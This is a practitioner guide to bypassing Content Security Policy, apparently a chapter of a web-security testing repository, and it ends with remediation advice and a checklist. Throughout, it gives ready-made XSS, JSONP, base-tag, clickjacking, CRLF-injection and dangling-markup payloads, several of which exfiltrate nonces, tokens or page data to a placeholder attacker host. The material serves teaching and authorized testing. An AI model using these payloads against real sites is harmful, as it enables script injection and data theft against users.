# CSP Bypass — Reading, Weakening, and Breaking Content Security Policy

> **Level:** Practitioner → Research · **Impact:** script execution where CSP is the last control, data exfiltration through HTML injection, clickjacking · **CWE-79** for the underlying XSS, **CWE-1021** for framing

> **Authorized use only.** A CSP bypass is still exploitation. Test on labs, your own applications, or targets whose scope explicitly permits XSS and client-side testing. Do not attack third-party origins that merely appear in a policy.

---

## TL;DR

CSP is a browser-enforced allowlist for resource loading and some navigation, **not an HTML sanitizer**. Bypasses come from five places: a source expression that still permits attacker script (`'unsafe-inline'`, `'unsafe-eval'`, JSONP, user uploads, a reused nonce), a missing directive that lets injected HTML change URL resolution or exfiltrate data (`base-uri`, `form-action`, `frame-ancestors`), a trusted-script gadget under `'strict-dynamic'`, a permissive Trusted Types policy, or a policy assembled from unescaped input. Read the **effective** policy first: multiple headers intersect, meta tags cover less than headers, and `Content-Security-Policy-Report-Only` blocks nothing.

---

## 1. What CSP actually enforces

### 1.1 Syntax

```http
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd0m' 'strict-dynamic' https://cdn.example.com; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'; report-uri /csp-report
```

- Directive names are case-insensitive; source values are generally case-sensitive except scheme/host normalization. Unknown directives and malformed sources are ignored.
- If a directive appears twice in one policy, the **first** wins; a missing directive falls back per the spec, most importantly to `default-src`.

### 1.2 Directive map

| Directive | Governs | Attacker relevance |
|---|---|---|
| `default-src` | Fallback for fetch directives without their own value | If absent, unlisted resource types are unrestricted |
| `script-src` | Classic/module scripts, workers' imports, `javascript:` URLs, handlers | Primary target |
| `script-src-elem` / `script-src-attr` | `<script>` elements / inline handlers and `javascript:` URLs | More specific values override `script-src` |
| `style-src` | `<style>`, `style=`, CSSOM-injected styles | CSS injection enables nonce theft and exfiltration |
| `img-src` | Images, CSS images, favicons | Common exfiltration channel when script is blocked |
| `connect-src` | `fetch`, XHR, WebSocket, `sendBeacon`, `<a ping>` | Exfiltration and data theft |
| `object-src` | `<object>`, `<embed>`, `<applet>` | Legacy plugin/HTML execution; should be `'none'` |
| `base-uri` | `<base href>` | Missing value allows relative-URL hijacking |
| `form-action` | Form submission targets | Missing value allows injected forms to exfiltrate |
| `frame-ancestors` | Who may embed this document | Missing value enables clickjacking |
| `report-uri` / `report-to` | Violation report endpoints | Leaks document URLs, blocked URIs, script samples |
| `sandbox` | Iframe-like sandbox on the document | Can disable scripts or isolate origin; often misconfigured |
| `require-trusted-types-for` / `trusted-types` | Trusted Types at DOM sinks / policy allowlist | Relevant to DOM XSS, not server-rendered HTML |
| `nonce-` / `sha256-` / `strict-dynamic` / `unsafe-inline` / `unsafe-eval` / `wasm-unsafe-eval` | Source keywords | See §1.3; these decide most bypasses |

`default-src` does **not** cover `base-uri`, `form-action`, `frame-ancestors`, `report-uri`, or `sandbox`; set those explicitly.

### 1.3 Source expressions

| Source | Meaning | Bypass angle |
|---|---|---|
| `'self'` | Same scheme/host/port | Same-origin uploads, JSON endpoints, open redirects |
| `'none'` | Nothing matches | Check `script-src-elem`/`script-src-attr` overrides |
| `'unsafe-inline'` | Inline scripts, handlers, `javascript:` URLs | Direct XSS if HTML injection exists |
| `'unsafe-eval'` | `eval`, `Function`, string timers, some compilers | Framework gadgets, `setTimeout('...')` |
| `'wasm-unsafe-eval'` | WebAssembly compilation | Wasm exploit logic; `'unsafe-eval'` implies it |
| `'strict-dynamic'` | Trust propagates from nonce/hash scripts to scripts they create | DOM XSS gadgets in trusted bundles |
| `'nonce-<base64>'` | Specific `<script>`/`<style>` element | Static, reused, predictable, or stolen nonce |
| `'sha256-<base64>'` | Exact inline bytes; `'unsafe-hashes'` for handlers | A hashed script that contains a gadget |
| Host source | Scheme/host/port, optional path | JSONP, uploads, redirects, subdomain takeover |

### 1.4 Multiple policies intersect

Each CSP header is enforced independently; a resource must satisfy **all** of them, so the effective policy is the intersection. Adding a second header cannot weaken the first. A comma-separated header is also multiple policies. A script from `https://cdn.example.com` passes the second example below but fails the first unless `default-src` also allows it:

```http
Content-Security-Policy: default-src 'self'
Content-Security-Policy: script-src 'self' https://cdn.example.com
```

Enumerate every header and meta tag. A meta `http-equiv` policy applies only to content **after** the element, ignores `frame-ancestors`, `report-uri`, and `sandbox`, and may coexist with a header; if `frame-ancestors` appears only in meta, it does nothing. `Content-Security-Policy-Report-Only` is **not enforced**; a page with only Report-Only has no CSP protection.

---

## 2. Reading a policy like an attacker

Collect headers with `curl -sI "https://$TARGET/" | grep -i '^content-security-policy'` and check HTML meta tags; include API responses, error pages, redirects, and cached variants. A CDN may add, strip, or rewrite the header; compare `curl` with DevTools → Network.

### 2.2 Resolve the effective script policy

```text
<script src=...>            script-src-elem  →  script-src  →  default-src
onclick=... / javascript:   script-src-attr  →  script-src  →  default-src
```

For an inline `<script>`, `script-src`/`script-src-elem` must contain `'unsafe-inline'`, or the element must carry a matching nonce/hash. **If a nonce or hash is present, browsers ignore `'unsafe-inline'` for scripts** (CSP2+). That single rule decides many assessments.

### 2.3 Annotated example

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-abc123' 'strict-dynamic' https://cdn.example.com;
  style-src 'self' 'unsafe-inline';
  img-src *;
  connect-src 'self';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self'
```

- Inline `<script>` needs `abc123`; `'unsafe-inline'` is absent.
- `'strict-dynamic'` makes CSP3 browsers ignore `'self'` and the CDN host for script elements; trust starts at the nonce and propagates to scripts the trusted script creates.
- `style-src 'unsafe-inline'` allows CSS injection and nonce probing; `img-src *` is a wide exfiltration channel.
- `connect-src 'self'` blocks `fetch` to your listener but not navigation or forms; `base-uri`, `form-action`, `object-src`, and `frame-ancestors` are closed.

### 2.4 Questions that determine the bypass

1. Is `script-src` missing? Then `default-src` decides; if both are missing, scripts are unrestricted.
2. Does `script-src` contain `'unsafe-inline'` and no nonce/hash? Direct inline XSS.
3. Does it contain `'unsafe-eval'`? Look for an eval sink or framework compiler.
4. Is there a nonce/hash? Is it static, reused, cached, or stealable with CSS? Is `'strict-dynamic'` present with a trusted-script gadget?
5. Which hosts are allowlisted? For each: JSONP, uploads, open redirects, path restrictions, subdomain takeover.
6. Is `base-uri` missing? Try `<base>`. Is `form-action` missing? Try an injected form. Is `frame-ancestors` missing? Clickjacking. Is Trusted Types present with a permissive policy?
7. Is the CSP built from request data (`;`, CRLF, quotes)? Does `report-uri` point somewhere attacker-influenced or third-party?

---

## 3. Bypass catalog

### 3.1 `'unsafe-inline'` — the direct path

If `script-src` has `'unsafe-inline'` and no nonce/hash, HTML injection is script execution:

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

Event handlers and `javascript:` URLs count as inline script; `script-src-attr 'none'` blocks them even when inline `<script>` is allowed. A nonce/hash makes browsers ignore `'unsafe-inline'`, so the same injection fails unless the nonce is known. `style-src 'unsafe-inline'` enables CSS exfiltration and nonce probing.

### 3.2 `'unsafe-eval'` — code from strings

```js
eval('alert(1)');
Function('alert(1)')();
setTimeout('alert(1)', 0);
```

This matters when injection lands in a string a framework later compiles, or an allowlisted library uses `eval`/`Function`. `'wasm-unsafe-eval'` separately allows `WebAssembly.compile`/`instantiate`; `'unsafe-eval'` implies it.

AngularJS is the classic library gadget. If the policy allows an Angular build from a CDN and the app bootstraps Angular, an injected template can execute:

```html
<div ng-app ng-csp>{{constructor.constructor('alert(1)')()}}</div>
```

`constructor.constructor` reaches `Function`, so this needs `'unsafe-eval'` in modern browsers; version-specific CSP-mode gadgets have also reached execution without a direct `eval`. Verify the version and browser.

### 3.3 Missing `base-uri` — relative URL hijacking

```html
<base href="https://$ATTACKER/">
<script src="/static/app.js"></script>
```

The browser resolves the script to `https://$ATTACKER/static/app.js`. A valid **nonce** authorizes the element, so it loads from the attacker host; URL-based authorization requires the resolved URL to match `script-src` (`'self'` will not; `https:`, `*`, or an allowlisted host will). `base-uri 'none'` fixes this, and the same trick redirects links/forms even when script is blocked.

### 3.4 Allowlisted hosts: JSONP and library gadgets

A host allowlist trusts **any** script the host serves. JSONP endpoints let an attacker control that script:

```html
<script src="https://cdn.example.com/jsonp?callback=alert(1)//"></script>
```

If the callback is reflected without identifier validation, the response becomes `alert(1)//({"ok":true})`; `//` comments out the rest. Common parameters: `callback`, `cb`, `jsonp`, `jsonpCallback`, `wrap`, `_callback`. Some endpoints require a dotted identifier or wrap the value; characterize the validation first.

Library gadgets are the other half. If the allowlist includes a CDN path hosting AngularJS, jQuery, or a script loader, inject the library and find a DOM sink:

```html
<script src="https://cdn.example.com/angular/1.8.2/angular.min.js"></script>
<div ng-app>{{7*7}}</div>
```

A library gadget needs the library allowlisted and the page to evaluate attacker-controlled markup; check versions, since AngularJS sandbox/CSP behavior changed across releases.

### 3.5 Allowlisted host with user-uploaded JavaScript

```html
<script src="https://cdn.example.com/uploads/avatars/x.js"></script>
```

Look for upload endpoints accepting `.js`, `.mjs`, `.json`, `.svg`, or arbitrary extensions; buckets serving objects as `application/javascript` or without `X-Content-Type-Options: nosniff`; path allowlists such as `https://cdn.example.com/u/` with writable user directories; and JSON endpoints returning user-controlled data valid as a classic script. If the policy is `script-src 'self'`, upload a JavaScript file to `/uploads/` on the application origin and reference it. A JSON file containing `[alert(1)]` may execute where MIME enforcement is absent; `nosniff` and modern MIME checks often block it, so verify.

### 3.6 Path restrictions and open redirects

```http
Content-Security-Policy: script-src https://cdn.example.com/lib/
```

Direct traversal is normalized before matching (`/lib/../../evil.js` → `/evil.js`, blocked; `%2e%2e` is normalized too). The useful primitive is an **open redirect on the allowlisted host**:

```text
https://cdn.example.com/lib/redirect?url=https://$ATTACKER/x.js
```

CSP checks the initial expression and the redirect target; browser handling of the path after a redirect has historically been permissive while the host stays allowlisted. Confirm the final URL in the target browser. Wildcard hosts (`https://*.example.com`) trust every user-content, abandoned, or takeoverable subdomain.

### 3.7 Nonce and hash weaknesses

```html
<script nonce="static-value">alert(1)</script>
```

A nonce is only strong if it is unpredictable, unique per response, and unreusable. Common failures: hard-coded nonces, CDN-cached HTML, cross-user reuse, nonces in logs/errors, and attacker-supplied nonces. CSS injection can brute-force a DOM nonce with attribute selectors and a side channel:

```html
<style>
script[nonce^="a"] { background: url(https://$ATTACKER/nonce/a); }
script[nonce^="b"] { background: url(https://$ATTACKER/nonce/b); }
</style>
```

If `style-src` permits the CSS and the browser exposes the nonce to selectors, each matching prefix calls your listener. This is version-dependent; the practical test is whether the nonce changes between requests/users and whether an injected `<script nonce="seen-value">` runs.

Hashes are exact-content allowlists. They stop arbitrary injection, but a hashed script can contain a gadget (for example, one that reads `location.hash` into `innerHTML`). `'unsafe-hashes'` extends hashing to event handlers, but the hash must match the exact body, including whitespace and quoting.

### 3.8 `'strict-dynamic'` and DOM XSS gadgets

`'strict-dynamic'` makes CSP3 browsers ignore host allowlists, `'self'`, and `'unsafe-inline'` for script elements. Trust starts at a nonce/hash, then propagates to scripts that trusted scripts create:

```js
// trusted bundle
const s = document.createElement('script');
s.src = new URLSearchParams(location.search).get('load');
document.head.appendChild(s);
```

Controlling `load` makes the trusted bundle create an attacker script: `https://$TARGET/page?load=https://$ATTACKER/x.js`. Other propagation patterns include `document.write('<script src="' + userInput + '"></script>')` and `element.innerHTML = '<script src="' + userInput + '"></script>'`.

`'strict-dynamic'` does **not** allow `eval`, `Function`, or inline handlers; it only covers script elements created by trusted scripts. The bug is therefore a DOM XSS gadget in a trusted bundle, not a missing nonce. DOM clobbering can supply the URL without script injection:

```html
<a id="load" href="https://$ATTACKER/x.js">x</a>
```

If the bundle reads `document.getElementById('load').href` or a global named `load`, the clobbered value becomes the script URL. Check `id`/`name` collisions and form elements shadowing globals.

### 3.9 Trusted Types bypass

```http
Content-Security-Policy: require-trusted-types-for 'script'; trusted-types app
```

The protection equals the quality of the policies:

```js
// permissive: equivalent to no protection
trustedTypes.createPolicy('app', { createHTML: s => s });

// still dangerous if the sanitizer allows active content
trustedTypes.createPolicy('app', {
  createHTML: s => DOMPurify.sanitize(s, { ADD_TAGS: ['script'] })
});
```

Bypass concepts: an identity policy; a sanitizer allowing `<script>`, handlers, or dangerous URLs; a sink Trusted Types does not cover in the target browser (navigation, `window.open`, some attribute assignments); a permissive `default` policy; or `trusted-types *`, which lets any script create a policy. Trusted Types protects DOM sinks, not server-rendered HTML, and cannot stop an attacker who already has script execution. Treat it as defense in depth.

### 3.10 `'none'`, fallbacks, and directive confusion

```http
Content-Security-Policy: script-src 'none'; script-src-elem https://cdn.example.com
```

`<script src="https://cdn.example.com/x.js">` is allowed by `script-src-elem`, while handlers fall back to `script-src 'none'`. Check `script-src-elem` and `script-src-attr` separately. If `script-src` and `default-src` are both absent, scripts are unrestricted; `default-src 'none'` with no `script-src` blocks them; `default-src 'self'` makes script-src inherit `'self'`.

Missing `object-src` leaves `<object>`/`<embed>` available; a `data:` object can render HTML in a plugin-like context. The `sandbox` directive is separate: `sandbox` without `allow-scripts` disables JavaScript; `allow-scripts` may create an opaque origin; `allow-scripts allow-same-origin` together can be dangerous for same-origin content.

### 3.11 `frame-ancestors` and clickjacking

```html
<iframe src="https://$TARGET/sensitive-action"
        style="opacity:0.0001;position:absolute;top:0;left:0;width:100%;height:100%">
</iframe>
<button style="position:absolute;top:300px;left:300px">Claim prize</button>
```

`frame-ancestors 'none'` blocks all framing; `'self'` allows same-origin ancestors. `X-Frame-Options: DENY` is a fallback, but CSP `frame-ancestors` takes precedence in supporting browsers and is ignored in meta. With `'self'`, user-uploaded HTML or XSS on any same-origin page can frame the target. Clickjacking chains with UI-only CSRF protections, drag-and-drop, permission prompts, and OAuth consent.

### 3.12 Dangling markup and exfiltration when script is blocked

CSP can block script while leaving HTML injection intact. **Dangling markup** leaves a tag open so the parser captures following HTML into a URL:

```html
<img src="https://$ATTACKER/?leak=
```

The parser consumes markup until a closing quote, which can include a CSRF token, email, or hidden input value. Variants:

```html
<base href="https://$ATTACKER/">
<form action="https://$ATTACKER/">
<meta http-equiv="refresh" content="0;url=https://$ATTACKER/?x=">
<link rel="prefetch" href="https://$ATTACKER/?x=">
<a ping="https://$ATTACKER/ping">click</a>
```

| Channel | Example | Directive | Notes |
|---|---|---|---|
| Image | `<img src="https://$ATTACKER/?d=...">` | `img-src` | CSS `background:url(...)` also uses `img-src` |
| Fetch/XHR/WebSocket | `fetch('https://$ATTACKER/?d='+data)` | `connect-src` | Requires script |
| Beacon | `navigator.sendBeacon(...)` | `connect-src` | Requires script |
| Form | `<form action="https://$ATTACKER/">` | `form-action` | Missing `form-action` is a common gap |
| Link ping | `<a ping="https://$ATTACKER/ping">` | `connect-src` | User must click |
| Top-level navigation | `location='https://$ATTACKER/?d='+data` | Not covered | Requires script; `navigate-to` was not widely deployed |
| Meta refresh | `<meta http-equiv="refresh" content="0;url=...">` | Not covered | No script required |
| DNS prefetch | `<link rel="dns-prefetch" href="//$COLLAB">` | Not covered | Leaks a hostname/label |
| `<base>` | `<base href="https://$ATTACKER/">` | `base-uri` | Hijacks relative links/forms |

If `img-src 'self'` blocks direct images, look for a same-origin redirect to your host or an upload you can reference. CSP checks the image URL and, depending on browser, the redirect target; test rather than assume.

### 3.13 CSP injection and `report-uri` leakage

A CSP assembled from request data can be weakened:

```http
Content-Security-Policy: default-src 'self'; script-src 'self' <user-input>
```

If `<user-input>` is unvalidated, adding `https://cdn.example.com 'unsafe-inline'` expands the policy; a `;` may add a directive, and CRLF may split the header (`%0d%0aContent-Security-Policy: script-src 'unsafe-inline'`). Header splitting usually produces **multiple** policies, which intersect and cannot weaken the original. Dangerous cases are same-policy injection, a proxy replacing the original header, cache poisoning removing it, or a meta tag injected before the original policy. Test the actual response.

`report-uri`/`report-to` can leak `document-uri` (full URL, including query tokens), `blocked-uri`, `referrer`, `violated-directive`, `original-policy`, and `script-sample` (first 40 characters of an inline script). If the endpoint is third-party, attacker-controlled, or logs publicly, the policy becomes a data-leak channel and a payload oracle.

---

## 4. Bypass matrix

| Directive / weakness | Permits | Minimal bypass | Notes |
|---|---|---|---|
| `script-src 'unsafe-inline'` | Inline script, handlers, `javascript:` | `<script>alert(1)</script>`, `<img onerror=...>` | Nonce/hash disables it in modern browsers |
| `script-src 'unsafe-eval'` | String compilation | `eval`, `Function`, `setTimeout('...')` | Framework compilers, legacy libraries |
| Host allowlist + JSONP | Callback-controlled JS | `<script src="https://cdn.example.com/jsonp?callback=alert(1)//">` | Callback validation decides |
| Host allowlist + uploads | User-controlled JS | Upload `.js`, reference it | MIME/`nosniff`, path restrictions |
| Path-scoped host + open redirect | Redirect to attacker JS | `https://cdn.example.com/lib/redirect?url=https://$ATTACKER/x.js` | Verify redirect behavior |
| Missing `base-uri` | Relative URL hijack | `<base href="https://$ATTACKER/">` | Strongest with nonce'd relative scripts |
| Static/reused nonce | Trusted nonce reuse | `<script nonce="static">...</script>` | Check caching and cross-user reuse |
| CSS-readable nonce | Nonce theft | `script[nonce^="a"]{background:url(...)}` | Requires CSS injection and browser support |
| `'strict-dynamic'` + DOM gadget | Trusted script creates attacker script | `?load=https://$ATTACKER/x.js` | No eval/handlers; needs a gadget |
| Permissive Trusted Types policy | DOM XSS through a TT sink | `createHTML: s => s` | Check policy and sanitizer config |
| Missing `object-src` | Object/embed content | `<object data="...">` | `object-src 'none'` is standard |
| Missing `frame-ancestors` | Clickjacking | Invisible iframe overlay | Meta tag does not enforce it |
| Missing `form-action` | Form exfiltration | Injected form posts to attacker | Top-level navigation is not CSP-covered |
| `report-uri` to third party | URL/token leakage | Inject or observe reports | `script-sample` aids iteration |
| CSP built from input | Policy weakening | Add a source or directive | Multiple headers intersect; target same-policy injection |

---

## 5. Testing workflow and tooling

1. Capture headers and meta tags for every page and API response.
2. Resolve effective `script-src`, `script-src-elem`, and `script-src-attr`.
3. Identify the injection context: HTML text, attribute, JS string, DOM sink, or header.
4. Try the cheapest matching primitive: inline/handler if `'unsafe-inline'`; `eval`/`Function` if `'unsafe-eval'`; JSONP/upload/redirect if a host is allowlisted; `<base>` if `base-uri` is missing; a trusted-script gadget if `'strict-dynamic'`; form/meta/navigation exfiltration if script is fully blocked.
5. Confirm in a real browser with DevTools open; the console names the violated directive and blocked URI.
6. Confirm impact, not just `alert(1)`: session access, CSRF token read, account action, or exfiltration.
7. Save raw response headers, the injected request, and console output.

Tools: **browser DevTools** (authoritative), **Google CSP Evaluator** (heuristic policy review), **Burp** (scanner, Repeater, Logger), **PortSwigger Academy CSP labs**, a local **CSP report collector**, and **curl** for reproducible header capture.

| Test | Payload shape | Vulnerable result |
|---|---|---|
| Inline script | `<script>alert(1)</script>` | Dialog fires, no CSP block |
| Event handler | `<img src=x onerror=alert(1)>` | Handler runs |
| `javascript:` URL | `<a href="javascript:alert(1)">` | Runs on click |
| Eval | `eval('alert(1)')` in existing script context | Runs |
| Base hijack | `<base href="https://$ATTACKER/">` | Relative script/link resolves to attacker |
| JSONP | `<script src="https://cdn.example.com/jsonp?callback=alert(1)//">` | Callback executes |
| Upload | `<script src="/uploads/x.js">` | Uploaded JS executes |
| Redirect | Allowlisted path redirect to `$ATTACKER` | Script loads from attacker |
| Nonce reuse | `<script nonce="seen-value">` | Injected script executes |
| Strict-dynamic gadget | `?load=https://$ATTACKER/x.js` | Trusted script loads attacker script |
| Frame | Invisible iframe of `$TARGET` | Page renders inside frame |
| Form exfil | `<form action="https://$ATTACKER/">` | Form submits to attacker |

---

## 6. Chains and impact

| Primitive | Chain | Result |
|---|---|---|
| CSP bypass + HTML injection | Script execution → session/token theft | Account takeover; see [chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md) |
| Allowlisted upload + stored XSS | Persistent script in an admin-viewed page | Admin compromise |
| `'strict-dynamic'` gadget | DOM XSS in a trusted bundle | Script execution without inline injection |
| Missing `frame-ancestors` | Clickjacking + UI-only CSRF protection | Unauthorized state change |
| Missing `form-action` | Injected form + dangling markup | CSRF token or PII exfiltration |
| `report-uri` leak | Token in `document-uri` sent to third party | Session/credential leakage |
| CSP bypass + cache poisoning | Cached response without CSP | Mass XSS; see [17-cache-poisoning-deception.md](../vulns/17-cache-poisoning-deception.md) |

CSP is usually the **last line of defense** after an HTML injection bug. Report the underlying injection and the policy weakness separately; fixing one does not fix the other.

---

## 7. Remediation

### 7.1 Prefer a strict nonce/hash policy

```http
Content-Security-Policy:
  default-src 'none';
  script-src 'nonce-<random-per-response>' 'strict-dynamic' 'unsafe-inline' https:;
  style-src 'nonce-<random-per-response>';
  img-src 'self' data:;
  connect-src 'self';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self';
  report-uri /csp-report
```

- The nonce must be cryptographically random, unique per response, and never reused.
- `'strict-dynamic'` lets trusted scripts load dependencies; host allowlists become fallbacks for older browsers.
- `'unsafe-inline'` is ignored by modern browsers when a nonce is present; it exists only for older-browser fallback. Omit it if you do not need the fallback.
- Avoid allowlisting CDNs that host JSONP, user uploads, or libraries you do not control. If you must, scope the path and verify the host cannot serve attacker content.
- `base-uri 'none'`, `object-src 'none'`, `frame-ancestors 'none'`, and `form-action 'self'` close the non-script gaps.

### 7.2 Harden uploads and auxiliary origins

- Serve user uploads from a separate origin that is **not** in `script-src`.
- Send `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff` for user files.
- Disallow script MIME types and active content in upload validation; extension checks alone are insufficient.
- Avoid wildcard subdomains in `script-src`; one dangling subdomain becomes script execution.

### 7.3 Trusted Types and sanitization

- Enable `require-trusted-types-for 'script'` and restrict `trusted-types` to named, reviewed policies.
- Never create an identity policy (`createHTML: s => s`).
- Use a maintained sanitizer with an explicit allowlist and test bypasses against the exact configuration.
- Keep contextual output encoding as the primary XSS defense; CSP and Trusted Types are defense in depth.

### 7.4 Reporting and operations

- Send reports to a first-party endpoint you control; do not put tokens in URLs that appear in `document-uri`.
- Rate-limit and redact reports; treat `script-sample` as potentially sensitive.
- Monitor repeated violations from one source; they can indicate an active bypass attempt.
- Test the policy in the browsers your users actually use; CSP3 features degrade differently.

---

## 8. Checklist

- [ ] Captured every CSP header, including duplicates and Report-Only
- [ ] Captured meta CSP tags and noted their position
- [ ] Resolved effective `script-src`, `script-src-elem`, and `script-src-attr`
- [ ] Checked whether a nonce/hash disables `'unsafe-inline'`
- [ ] Checked `'unsafe-eval'`, `'wasm-unsafe-eval'`, and framework compilers
- [ ] Enumerated allowlisted hosts and tested JSONP, uploads, redirects
- [ ] Tested `<base>` when `base-uri` is missing
- [ ] Tested nonce reuse, caching, and CSS-based nonce theft where applicable
- [ ] Tested `'strict-dynamic'` gadgets and DOM clobbering
- [ ] Tested Trusted Types policy permissiveness
- [ ] Tested `frame-ancestors` with a real iframe
- [ ] Tested `form-action`, `img-src`, `connect-src`, and navigation exfiltration
- [ ] Checked CSP header/meta injection and `report-uri` leakage
- [ ] Confirmed execution in a real browser, not only with a scanner
- [ ] Saved raw headers, request, console output, and impact evidence
- [ ] Reported the underlying injection and policy weakness separately

---

## 9. Labs and references

- **PortSwigger Web Security Academy** — CSP labs: inline script, JSONP, AngularJS/CDN, file upload, redirect, dangling markup.
- **Google CSP Evaluator** — policy review and bypass hints.
- **OWASP** — Content Security Policy Cheat Sheet, XSS Prevention Cheat Sheet, WSTG-CLNT-01.
- **W3C CSP Level 2/3** — directive semantics, source matching, `strict-dynamic`, Trusted Types.
- **Browser documentation** — Chrome, Firefox, Safari support notes; behavior differs for redirects, nonce hiding, and meta directives.
- **PortSwigger Research** — CSP bypass, dangling markup, client-side path traversal.

**Next:** [00 WAF and filter bypass](00-waf-filter-bypass.md) · [01 Encoding and parsers](01-encoding-and-parsers.md) · [03 Auth logic bypass](03-auth-logic-bypass.md) · [XSS](../vulns/03-xss.md) · [XSS payload card](../payloads/xss.md)
